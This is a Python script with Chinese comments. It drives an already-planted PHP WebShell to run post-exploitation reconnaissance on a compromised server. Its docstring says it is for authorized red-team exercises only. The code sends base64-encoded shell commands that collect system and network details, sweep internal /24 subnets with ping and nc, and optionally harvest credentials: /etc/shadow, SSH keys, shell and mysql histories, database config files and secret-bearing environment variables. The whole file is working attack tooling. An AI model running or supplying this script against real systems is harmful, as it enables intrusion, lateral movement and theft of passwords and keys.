#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
内网信息收集脚本（通过 WebShell 执行）

用途：
    在已获得 WebShell 的基础上，通过 WebShell 执行内网信息收集命令。
    仅用于已授权的攻防演练。

使用方法：
    python internal_network_recon.py --webshell-url https://target/shell.php --webshell-password cmd
    python internal_network_recon.py --webshell-url https://target/shell.php --webshell-password cmd --networks 192.168.0.0/24
    python internal_network_recon.py --webshell-url https://target/shell.php --webshell-password cmd --scan-ports

输出：
    - 控制台：实时显示收集结果
    - JSON 文件：完整内网侦察报告
"""
import argparse
import json
import re
import ssl
import time
import urllib.request
import urllib.parse
import urllib.error
from datetime import datetime
import base64


def exec_via_webshell(url, password, cmd, timeout=30):
    """通过 WebShell 执行命令"""
    # 使用 base64 编码命令，避免特殊字符问题
    cmd_b64 = base64.b64encode(cmd.encode('utf-8')).decode('ascii')
    php_code = f'system(base64_decode("{cmd_b64}"));'
    payload = urllib.parse.urlencode({password: php_code})

    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0',
        'Content-Type': 'application/x-www-form-urlencoded',
    }

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    req = urllib.request.Request(url, data=payload.encode('utf-8'), method='POST', headers=headers)
    t0 = time.time()
    try:
        resp = urllib.request.urlopen(req, context=ctx, timeout=timeout)
        raw = resp.read().decode('utf-8', errors='replace')
        elapsed = time.time() - t0
        return True, raw, elapsed
    except urllib.error.HTTPError as e:
        raw = e.read().decode('utf-8', errors='replace') if e.fp else ''
        elapsed = time.time() - t0
        return False, raw, elapsed
    except Exception as e:
        elapsed = time.time() - t0
        return False, str(e), elapsed


def collect_network_info(url, password):
    """收集网络信息"""
    info = {}

    # 接口信息
    print('[*] 收集网络接口信息...')
    ok, output, _ = exec_via_webshell(url, password, 'ip addr 2>/dev/null || ifconfig -a')
    info['interfaces'] = output if ok else '收集失败'

    # 路由表
    print('[*] 收集路由表...')
    ok, output, _ = exec_via_webshell(url, password, 'ip route 2>/dev/null || route -n')
    info['routes'] = output if ok else '收集失败'

    # ARP 表
    print('[*] 收集 ARP 表...')
    ok, output, _ = exec_via_webshell(url, password, 'arp -a 2>/dev/null || arp -an')
    info['arp'] = output if ok else '收集失败'

    # hosts 文件
    print('[*] 收集 /etc/hosts...')
    ok, output, _ = exec_via_webshell(url, password, 'cat /etc/hosts')
    info['hosts'] = output if ok else '收集失败'

    # 监听端口
    print('[*] 收集监听端口...')
    ok, output, _ = exec_via_webshell(url, password, 'netstat -tlnp 2>/dev/null || ss -tlnp')
    info['listening_ports'] = output if ok else '收集失败'

    # 已建立连接
    print('[*] 收集已建立连接...')
    ok, output, _ = exec_via_webshell(url, password, 'netstat -tnp 2>/dev/null || ss -tnp')
    info['established_connections'] = output if ok else '收集失败'

    return info


def scan_network(url, password, network, ports=None):
    """扫描网段存活主机和端口"""
    results = {'network': network, 'hosts': []}

    # 解析网段
    try:
        if '/' in network:
            base, prefix = network.split('/')
            prefix = int(prefix)
            if prefix == 24:
                base_parts = base.split('.')
                base_ip = f'{base_parts[0]}.{base_parts[1]}.{base_parts[2]}'
            else:
                print(f'[!] 暂仅支持 /24 网段扫描，跳过 {network}')
                return results
        else:
            base_parts = network.split('.')
            base_ip = f'{base_parts[0]}.{base_parts[1]}.{base_parts[2]}'
    except:
        print(f'[!] 网段格式错误: {network}')
        return results

    # 存活主机探测
    print(f'[*] 扫描网段 {base_ip}.0/24 存活主机...')
    cmd = f'for i in $(seq 1 254); do ping -c 1 -W 1 {base_ip}.$i | grep "bytes from" | cut -d" " -f4 | cut -d":" -f1 & done; wait'
    ok, output, elapsed = exec_via_webshell(url, password, cmd, timeout=120)
    alive_hosts = [h.strip() for h in output.strip().split('\n') if h.strip()] if ok else []
    print(f'[+] 发现 {len(alive_hosts)} 个存活主机 ({elapsed:.1f}s)')

    # 端口扫描
    if ports and alive_hosts:
        port_list = ports.split(',')
        print(f'[*] 扫描端口: {ports}')
        for host in alive_hosts:
            host_info = {'ip': host, 'ports': []}
            for port in port_list:
                port = port.strip()
                cmd = f'nc -zv -w1 {host} {port} 2>&1 | grep -i "succeeded\\|open"'
                ok, output, _ = exec_via_webshell(url, password, cmd, timeout=10)
                if ok and output.strip():
                    host_info['ports'].append({'port': port, 'status': 'open', 'detail': output.strip()})
                    print(f'  [+] {host}:{port} OPEN')
            results['hosts'].append(host_info)

    return results


def collect_system_info(url, password):
    """收集系统信息"""
    info = {}

    print('[*] 收集系统信息...')
    commands = {
        'os_info': 'cat /etc/os-release 2>/dev/null || cat /etc/redhat-release 2>/dev/null',
        'kernel': 'uname -a',
        'current_user': 'id',
        'hostname': 'hostname',
        'uptime': 'uptime',
        'processes': 'ps aux 2>/dev/null | head -50',
        'cron_jobs': 'cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d/ 2>/dev/null',
        'suid_files': 'find / -perm -4000 -type f 2>/dev/null | head -30',
        'sudo_perms': 'sudo -l 2>/dev/null',
        'installed_tools': 'which nmap python python3 perl ruby gcc curl wget nc ncat redis-cli mysql psql docker 2>/dev/null',
    }

    for key, cmd in commands.items():
        ok, output, _ = exec_via_webshell(url, password, cmd, timeout=30)
        info[key] = output if ok else '收集失败'
        print(f'  [{key}] {"OK" if ok else "FAIL"} ({len(output)} bytes)')

    return info


def collect_credentials(url, password):
    """收集凭据信息"""
    creds = {}

    print('[*] 收集凭据信息...')
    commands = {
        'shadow': 'cat /etc/shadow 2>/dev/null',
        'passwd': 'cat /etc/passwd 2>/dev/null',
        'ssh_keys': 'find / -name "id_rsa" -o -name "id_ed25519" -o -name "authorized_keys" 2>/dev/null',
        'bash_history': 'cat ~/.bash_history 2>/dev/null; cat /root/.bash_history 2>/dev/null',
        'mysql_history': 'cat ~/.mysql_history 2>/dev/null',
        'db_configs': 'find / -name "database.php" -o -name "config.php" -o -name "db.php" -o -name "application.yml" -o -name "application.properties" 2>/dev/null | head -20',
        'env_vars': 'env 2>/dev/null | grep -i "pass\\|key\\|token\\|secret"',
    }

    for key, cmd in commands.items():
        ok, output, _ = exec_via_webshell(url, password, cmd, timeout=30)
        creds[key] = output if ok else '收集失败'
        print(f'  [{key}] {"OK" if ok else "FAIL"} ({len(output)} bytes)')

    return creds


def main():
    parser = argparse.ArgumentParser(description='内网信息收集脚本（通过 WebShell 执行）')
    parser.add_argument('--webshell-url', required=True, help='WebShell URL')
    parser.add_argument('--webshell-password', required=True, help='WebShell 密码')
    parser.add_argument('--networks', help='逗号分隔的待扫描网段，如 192.168.0.0/24,192.168.10.0/24')
    parser.add_argument('--ports', default='22,80,443,3306,6379,8080,8443,445,139,135', help='逗号分隔的待扫描端口')
    parser.add_argument('--scan-ports', action='store_true', help='扫描存活主机端口')
    parser.add_argument('--collect-creds', action='store_true', help='收集凭据信息')
    parser.add_argument('--output', default='internal_recon.json', help='输出 JSON 文件')
    args = parser.parse_args()

    print('=' * 70)
    print('内网信息收集脚本')
    print('=' * 70)
    print(f'WebShell: {args.webshell_url}')
    print(f'网段: {args.networks or "不扫描"}')
    print(f'端口扫描: {"是" if args.scan_ports else "否"}')
    print(f'凭据收集: {"是" if args.collect_creds else "否"}')
    print('=' * 70)
    print()

    # 验证 WebShell 连通性
    print('[*] 验证 WebShell 连通性...')
    ok, output, _ = exec_via_webshell(args.webshell_url, args.webshell_password, 'id')
    if not ok or 'uid=' not in output:
        print(f'[!] WebShell 连接失败: {output[:200]}')
        return
    print(f'[+] WebShell 连接成功: {output.strip()}')
    print()

    report = {
        'target': args.webshell_url,
        'timestamp': datetime.now().isoformat(),
        'webshell_verified': True,
    }

    # 1. 系统信息
    print('[阶段 1] 收集系统信息')
    report['system_info'] = collect_system_info(args.webshell_url, args.webshell_password)
    print()

    # 2. 网络信息
    print('[阶段 2] 收集网络信息')
    report['network_info'] = collect_network_info(args.webshell_url, args.webshell_password)
    print()

    # 3. 内网扫描
    if args.networks:
        print('[阶段 3] 内网网段扫描')
        networks = args.networks.split(',')
        scan_results = []
        for net in networks:
            net = net.strip()
            if net:
                result = scan_network(
                    args.webshell_url, args.webshell_password, net,
                    args.ports if args.scan_ports else None
                )
                scan_results.append(result)
        report['network_scan'] = scan_results
        print()

    # 4. 凭据收集
    if args.collect_creds:
        print('[阶段 4] 收集凭据信息')
        report['credentials'] = collect_credentials(args.webshell_url, args.webshell_password)
        print()

    # 保存报告
    with open(args.output, 'w', encoding='utf-8') as f:
        json.dump(report, f, ensure_ascii=False, indent=2)

    print('=' * 70)
    print(f'内网侦察完成，报告已保存到: {args.output}')
    print('=' * 70)

    # 输出摘要
    print('\n摘要:')
    if 'system_info' in report:
        print(f'  系统: {report["system_info"].get("os_info", "N/A")[:100]}')
        print(f'  内核: {report["system_info"].get("kernel", "N/A")[:100]}')
        print(f'  用户: {report["system_info"].get("current_user", "N/A")[:100]}')
    if 'network_scan' in report:
        for scan in report['network_scan']:
            alive_count = len(scan.get('hosts', []))
            print(f'  网段 {scan["network"]}: {alive_count} 个存活主机')


if __name__ == '__main__':
    main()
